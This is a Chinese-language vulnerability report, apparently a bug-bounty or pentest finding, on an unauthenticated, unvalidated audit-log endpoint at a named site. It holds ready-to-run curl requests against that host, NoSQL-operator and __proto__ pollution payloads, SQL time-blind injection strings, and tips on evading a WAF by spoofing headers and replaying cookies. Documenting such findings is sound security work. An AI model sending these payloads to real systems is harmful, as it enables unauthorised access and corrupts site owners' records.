# bitiantian.xyz POST /api/redeem/log 匿名可写 + 零字段校验（兑换审计台账污染）

## 1. 前置条件
- 目标站点公网可达；**无需任何账号、Cookie、Authorization、orderProof、签名**。
- 不需要先建单、不需要有效的兑换凭证码。
- 接口位置来自前端 `/redeem.html` 内联 JS：客户每次验证兑换凭证后由 `reportRedeem(payload)` 异步上报，
  注释原文「把每次充值结果报回自家后台留个台账（只报兑换凭证和成败，不含 AuthSession）。这是给站主看的记录」。
- 本环境实测经平台代理出口（未加 `--noproxy '*'`）；若代理改写响应，改直连复测。

## 2. 复现步骤

### 步骤 0（门禁/基线）：空 payload 必须被拒，排除「通配 200」
```bash
H='https://bitiantian.xyz'
curl -sS -k -X POST "$H/api/redeem/log" \
  -H 'content-type: application/json' \
  --data-binary '{}' \
  -w ' [HTTP=%{http_code}]\n'
```
实测：
```
HTTP 400
{"error":"缺少兑换凭证"}
```
这条对照是本类目标最关键的防误报步骤：说明服务端确实是业务逻辑在挑 `code` 字段，而不是无脑回 200。

### 步骤 1（主判据）：零凭据写入台账
```bash
curl -sS -k -X POST "$H/api/redeem/log" \
  -H 'content-type: application/json' \
  --data-binary '{"code":"BTTTEST123","action":"verify"}' \
  -w ' [HTTP=%{http_code}]\n'
```
实测：
```
HTTP 200
{"ok":true}
```
请求中不存在 Cookie、Authorization、orderProof 或任何签名头。

### 步骤 2（零字段校验矩阵）：任意类型/任意内容都入库
```bash
for BODY in \
  '{"code":["BTTTEST123","x"],"action":"verify"}' \
  '{"code":{"$ne":null},"action":"verify"}' \
  '{"code":123456,"action":"verify"}' \
  '{"code":true,"action":"verify"}' \
  "{\"code\":\"BTTTEST123'\",\"action\":\"verify\"}" \
  '{"code":"x","__proto__":{"code":"BTTTEST123"}}' ; do
  curl -sS -k -X POST "$H/api/redeem/log" \
    -H 'content-type: application/json' --data-binary "$BODY" \
    -w " [HTTP=%{http_code}]\n"
done
```
实测全部 `HTTP 200 {"ok":true}`：字符串（含单引号）、数组、对象（`$ne`）、数字、布尔、`__proto__` 原型污染载荷一律被接受。
连续 6 发不同 payload 全部 200，**未见 429 或任何频控**。

### 步骤 3（并列阴性，必做）：该端点没有 SQL 时间盲注
```bash
curl -sS -k -X POST "$H/api/redeem/log" -H 'content-type: application/json' \
  --data-binary "{\"code\":\"BTTTEST123\",\"action\":\"verify' AND SLEEP(3)-- -\"}" \
  -w '\n[time_total=%{time_total}] [HTTP=%{http_code}]\n'
# 同类变体：';SELECT pg_sleep(3)-- -    ';WAITFOR DELAY '0:0:3'-- -
```
实测三族 payload 均 `200 {"ok":true}`、耗时 0.60~0.66s（基线 0.62s），**无时间盲注**。
结论：不要在这条线上继续挖 SQLi，`action` 字段未被拼接进 SQL（至少不是同步时间可观测的注入点）。

## 3. 判据（三条同时成立才报）
1. 空 payload（`{}` 或缺失 `code`）→ 4xx 且带明确错误文案（如 `{"error":"缺少兑换凭证"}`），证明接口是有字段语义的真实逻辑；
2. 不带任何凭据的 POST 带一个 `code` → 2xx `{"ok":true}`（或等价成功语义），即匿名写入成功；
3. 同一接口在非字符串类型（数组/对象/数字/布尔）下仍返回成功，说明字段零校验；连续多发不见频控。
补充：若能把写入结果反射到站主侧（后台台账页、导出、对账接口），则危害升级；本实例未能读回，故只算写侧完整性。

## 4. 常见失败原因 / 误判排除
- **所有请求都 200**：先做步骤 0 的空 payload 对照。若空 payload 也 200，说明打到的是通配兜底/静态桩（CDN 或 SPA fallback），不是真实接口，别报。
- **404 / 405**：接口改名或路径前缀变化；回 `/redeem.html` 重新抓内联 JS 里的 `fetch(...)` 地址与请求体字段名。
- **401 / 403 / CSRF 报错**：目标已打补丁（加了会话或同源校验），或前置 WAF 拦截；换直连、带浏览器 UA 与同源 `Origin`/`Referer` 复测，必要时从 `/redeem.html` 页面上下文里带 Cookie 重放。
- **429**：说明已上频控；本实例无频控，命中 429 时应立即退避，不要继续灌。
- **写成功但读不到**：正常。本接口是**只写不可读**的台账写入端，验证到此为止；不要为「证明真的入库」去猜测后台路径或做删除/覆盖操作。
- **走代理导致响应被改写或流量不录制**：以响应原文与可复现命令为准；必要时 `--noproxy '*'` 直连复测。

## 5. 影响与放大面
- 任意未认证者可无限量向站主的兑换审计台账写入记录，且可伪造**任意兑换凭证号 + 任意成败结论**（成功/失败由 `action` 等字段决定）。
- 直接后果是**审计与售后对账依据被污染**：站主看到大量不存在的兑换成功/失败记录，无法区分真实客户与伪造项；若后续以台账为准做补发、退款判定，存在误导决策风险。
- 危害上限评估：该端点为纯写入投影，**不能读取既有记录、不能推进订单/兑换状态、不能直接换取权益**，故严重度定 low（数据完整性/审计可信度）。
- 关联面：同一 `/api/*` 命名空间下的建单与读取接口应一并核查鉴权模型（同站 `/api/pay/*` 另有 BOLA 类问题，见独立条目）。

## 6. 与本条并列的次生结论
- `code` 字段接受对象 `{"$ne":null}` 与 `__proto__` 载荷但均 200 → 后端未做 schema 校验；未见 NoSQL 语义生效痕迹（仅记录写入成功，未观察到查询行为改变），不要据此直接断言 NoSQL 注入。
- SQL 时间盲注三族 payload 全阴性（见步骤 3）→ 该入口的 SQLi 方向已证否，勿重复尝试。